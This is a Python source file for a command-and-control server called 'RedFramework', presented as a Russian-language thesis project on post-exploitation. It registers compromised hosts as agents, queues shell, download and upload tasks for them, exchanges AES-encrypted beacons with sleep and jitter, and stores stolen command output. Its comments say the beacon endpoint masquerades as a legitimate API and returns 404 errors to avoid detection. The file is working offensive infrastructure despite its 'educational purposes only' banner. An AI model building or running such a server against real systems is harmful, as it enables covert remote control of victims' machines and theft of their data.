"""
RedFramework C2 Server
Дипломная работа - Исследование методов постэксплуатации
"""

from fastapi import FastAPI, HTTPException, Request, Response
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
from typing import Optional, List
from datetime import datetime
import sqlite3
import base64
import json
import os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

app = FastAPI(
    title="RedFramework C2",
    description="Command & Control Server для исследования безопасности",
    version="1.0.0"
)

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

# ============== Конфигурация ==============

ENCRYPTION_KEY = os.urandom(32)  # В проде - из конфига
DB_PATH = "redframework.db"

# ============== Модели ==============

class Agent(BaseModel):
    agent_id: str
    hostname: str
    username: str
    ip: str
    os: str
    integrity: str  # Low/Medium/High/System
    last_seen: Optional[datetime] = None

class Task(BaseModel):
    task_id: str
    agent_id: str
    task_type: str  # shell, module, download, upload
    command: str
    args: Optional[dict] = None
    status: str = "pending"  # pending, running, completed, failed
    result: Optional[str] = None

class BeaconRequest(BaseModel):
    data: str  # Base64 + AES encrypted

class BeaconResponse(BaseModel):
    data: str  # Base64 + AES encrypted

# ============== Криптография ==============

class Crypto:
    def __init__(self, key: bytes):
        self.aesgcm = AESGCM(key)

    def encrypt(self, plaintext: bytes) -> bytes:
        nonce = os.urandom(12)
        ciphertext = self.aesgcm.encrypt(nonce, plaintext, None)
        return base64.b64encode(nonce + ciphertext)

    def decrypt(self, data: bytes) -> bytes:
        raw = base64.b64decode(data)
        nonce = raw[:12]
        ciphertext = raw[12:]
        return self.aesgcm.decrypt(nonce, ciphertext, None)

crypto = Crypto(ENCRYPTION_KEY)

# ============== База данных ==============

def init_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()

    c.execute('''CREATE TABLE IF NOT EXISTS agents (
        agent_id TEXT PRIMARY KEY,
        hostname TEXT,
        username TEXT,
        ip TEXT,
        os TEXT,
        integrity TEXT,
        first_seen TIMESTAMP,
        last_seen TIMESTAMP
    )''')

    c.execute('''CREATE TABLE IF NOT EXISTS tasks (
        task_id TEXT PRIMARY KEY,
        agent_id TEXT,
        task_type TEXT,
        command TEXT,
        args TEXT,
        status TEXT,
        result TEXT,
        created_at TIMESTAMP,
        completed_at TIMESTAMP,
        FOREIGN KEY (agent_id) REFERENCES agents(agent_id)
    )''')

    conn.commit()
    conn.close()

init_db()

# ============== API Endpoints ==============

@app.get("/")
async def root():
    return {"status": "online", "framework": "RedFramework", "version": "1.0.0"}

# ---------- Beacon Endpoint (для агентов) ----------

@app.post("/api/v1/beacon")
async def beacon(request: Request):
    """
    Основной endpoint для коммуникации с агентами
    Маскируется под легитимный API
    """
    try:
        body = await request.body()

        # Расшифровка данных от агента
        decrypted = crypto.decrypt(body)
        agent_data = json.loads(decrypted)

        agent_id = agent_data.get("agent_id")

        # Регистрация/обновление агента
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()

        c.execute('''INSERT OR REPLACE INTO agents
            (agent_id, hostname, username, ip, os, integrity, first_seen, last_seen)
            VALUES (?, ?, ?, ?, ?, ?,
                COALESCE((SELECT first_seen FROM agents WHERE agent_id = ?), ?), ?)''',
            (agent_id, agent_data.get("hostname"), agent_data.get("username"),
             agent_data.get("ip"), agent_data.get("os"), agent_data.get("integrity"),
             agent_id, datetime.now(), datetime.now()))

        # Получение задач для агента
        c.execute('''SELECT task_id, task_type, command, args FROM tasks
                     WHERE agent_id = ? AND status = "pending"''', (agent_id,))
        tasks = c.fetchall()

        # Обновляем статус задач
        for task in tasks:
            c.execute('UPDATE tasks SET status = "sent" WHERE task_id = ?', (task[0],))

        conn.commit()
        conn.close()

        # Формируем ответ
        response_data = {
            "tasks": [
                {
                    "id": t[0],
                    "type": t[1],
                    "command": t[2],
                    "args": json.loads(t[3]) if t[3] else None
                } for t in tasks
            ],
            "sleep": 30,
            "jitter": 20
        }

        encrypted_response = crypto.encrypt(json.dumps(response_data).encode())
        return Response(content=encrypted_response, media_type="application/octet-stream")

    except Exception as e:
        # Возвращаем 404 чтобы не палиться
        raise HTTPException(status_code=404, detail="Not Found")

@app.post("/api/v1/result")
async def task_result(request: Request):
    """Получение результатов выполнения задач"""
    try:
        body = await request.body()
        decrypted = crypto.decrypt(body)
        result_data = json.loads(decrypted)

        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()

        c.execute('''UPDATE tasks SET status = "completed", result = ?,
                     completed_at = ? WHERE task_id = ?''',
            (result_data.get("result"), datetime.now(), result_data.get("task_id")))

        conn.commit()
        conn.close()

        return Response(content=b"OK", status_code=200)

    except Exception as e:
        raise HTTPException(status_code=404, detail="Not Found")

# ---------- Operator API ----------

@app.get("/api/agents")
async def list_agents():
    """Список всех агентов"""
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('SELECT * FROM agents ORDER BY last_seen DESC')
    agents = c.fetchall()
    conn.close()

    return [{
        "agent_id": a[0],
        "hostname": a[1],
        "username": a[2],
        "ip": a[3],
        "os": a[4],
        "integrity": a[5],
        "first_seen": a[6],
        "last_seen": a[7]
    } for a in agents]

@app.get("/api/agents/{agent_id}")
async def get_agent(agent_id: str):
    """Информация об агенте"""
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('SELECT * FROM agents WHERE agent_id = ?', (agent_id,))
    agent = c.fetchone()
    conn.close()

    if not agent:
        raise HTTPException(status_code=404, detail="Agent not found")

    return {
        "agent_id": agent[0],
        "hostname": agent[1],
        "username": agent[2],
        "ip": agent[3],
        "os": agent[4],
        "integrity": agent[5],
        "first_seen": agent[6],
        "last_seen": agent[7]
    }

@app.post("/api/agents/{agent_id}/task")
async def create_task(agent_id: str, task_type: str, command: str, args: dict = None):
    """Создание задачи для агента"""
    import uuid

    task_id = str(uuid.uuid4())[:8]

    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()

    c.execute('''INSERT INTO tasks (task_id, agent_id, task_type, command, args, status, created_at)
                 VALUES (?, ?, ?, ?, ?, "pending", ?)''',
        (task_id, agent_id, task_type, command, json.dumps(args) if args else None, datetime.now()))

    conn.commit()
    conn.close()

    return {"task_id": task_id, "status": "created"}

@app.get("/api/tasks")
async def list_tasks(agent_id: str = None):
    """Список задач"""
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()

    if agent_id:
        c.execute('SELECT * FROM tasks WHERE agent_id = ? ORDER BY created_at DESC', (agent_id,))
    else:
        c.execute('SELECT * FROM tasks ORDER BY created_at DESC')

    tasks = c.fetchall()
    conn.close()

    return [{
        "task_id": t[0],
        "agent_id": t[1],
        "task_type": t[2],
        "command": t[3],
        "args": json.loads(t[4]) if t[4] else None,
        "status": t[5],
        "result": t[6],
        "created_at": t[7],
        "completed_at": t[8]
    } for t in tasks]

# ---------- Listener Management ----------

listeners = {}

@app.post("/api/listeners/http")
async def create_http_listener(host: str = "0.0.0.0", port: int = 443):
    """Создание HTTP/HTTPS listener"""
    listener_id = f"http_{port}"
    listeners[listener_id] = {
        "type": "http",
        "host": host,
        "port": port,
        "status": "running"
    }
    return {"listener_id": listener_id, "status": "created"}

@app.get("/api/listeners")
async def list_listeners():
    """Список активных listeners"""
    return listeners

# ============== Запуск ==============

if __name__ == "__main__":
    import uvicorn
    print("""
    ╔═══════════════════════════════════════════════════════════╗
    ║                    RedFramework C2                        ║
    ║           Research & Educational Purposes Only            ║
    ╚═══════════════════════════════════════════════════════════╝
    """)
    uvicorn.run(app, host="0.0.0.0", port=8443, ssl_keyfile="key.pem", ssl_certfile="cert.pem")
